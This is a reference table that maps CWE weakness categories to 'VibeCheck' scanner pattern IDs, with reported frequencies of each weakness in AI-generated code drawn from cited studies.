| CWE ID | Name | VibeCheck Patterns | Frequency in AI Code |
|--------|------|-------------------|---------------------|
| CWE-22 | Path Traversal | VC-030 | 4.62% (Fu) |
| CWE-78 | OS Command Injection | VC-005 | 6.21% (Fu) |
| CWE-79 | Cross-Site Scripting | VC-012-017 | 9.55% (Fu), 86% fail (Veracode) |
| CWE-89 | SQL Injection | VC-001-003 | 4.30% (Fu), 20% fail (Veracode) |
| CWE-94 | Code Injection | VC-006 | 9.87% (Fu) |
| CWE-113 | CRLF Injection | VC-010 | Low |
| CWE-117 | Log Injection | VC-011 | 88% fail (Veracode) |
| CWE-209 | Sensitive Error Info | VC-040 | Common |
| CWE-215 | Debug Information | VC-049 | Common |
| CWE-250 | Unnecessary Privileges | VC-059 | Universal in Docker |
| CWE-269 | Improper Privilege Mgmt | VC-060 | Common in CI/CD |
| CWE-295 | Improper Cert Validation | VC-029 | Common |
| CWE-306 | Missing Authentication | VC-020 | Universal (DryRun) |
| CWE-327 | Broken Crypto Algorithm | VC-019, VC-026, VC-028 | 3+ instances (Fu) |
| CWE-329 | Unpredictable IV | VC-027 | Common |
| CWE-330 | Insufficiently Random | VC-025 | **18.15%** (Fu) — #1 |
| CWE-345 | Data Authenticity | VC-021 | Common |
| CWE-352 | CSRF | VC-022 | Common in SPA+API |
| CWE-362 | Race Conditions | VC-046, VC-047 | Less common |
| CWE-384 | Session Fixation | VC-024 | Common |
| CWE-390 | Error Without Action | VC-039 | 1.75% (Fu) |
| CWE-400 | Resource Consumption | VC-045, VC-056 | 8x more (CodeRabbit) |
| CWE-434 | Unrestricted Upload | VC-031 | Common |
| CWE-476 | NULL Pointer Deref | VC-057 | Common |
| CWE-502 | Insecure Deserialization | VC-032 | Less common |
| CWE-538 | Sensitive File Exposure | VC-051 | Common |
| CWE-602 | Client-Side Security | VC-061 | Common |
| CWE-611 | XXE | VC-008 | XML-specific |
| CWE-614 | Missing Secure Cookie | VC-023 | Very common |
| CWE-668 | Wrong Sphere Exposure | VC-052 | Common |
| CWE-693 | Protection Mechanism | VC-050 | Universal |
| CWE-770 | Unbounded Resources | VC-035 | Common |
| CWE-772 | Missing Resource Release | VC-042, VC-043 | 4.62% (Fu) |
| CWE-778 | Insufficient Logging | VC-063 | Common |
| CWE-798 | Hardcoded Credentials | VC-018 | 2.55% (Fu), ubiquitous |
| CWE-829 | Untrusted Functionality | VC-036 | **19.7%** (USENIX) |
| CWE-915 | Mass Assignment | VC-034 | Common |
| CWE-916 | Weak Password Hash | VC-019 | Common |
| CWE-942 | Permissive CORS | VC-048 | Extremely common |
| CWE-943 | NoSQL Injection | VC-004 | Common in MongoDB |
| CWE-1004 | Missing HttpOnly | VC-023 | Very common |
| CWE-1104 | Unmaintained Components | VC-037, VC-038 | 44-49% (Endor Labs) |
| CWE-1333 | ReDoS | VC-033 | Common in validation |
| CWE-1336 | Template Injection | VC-009 | Less frequent |
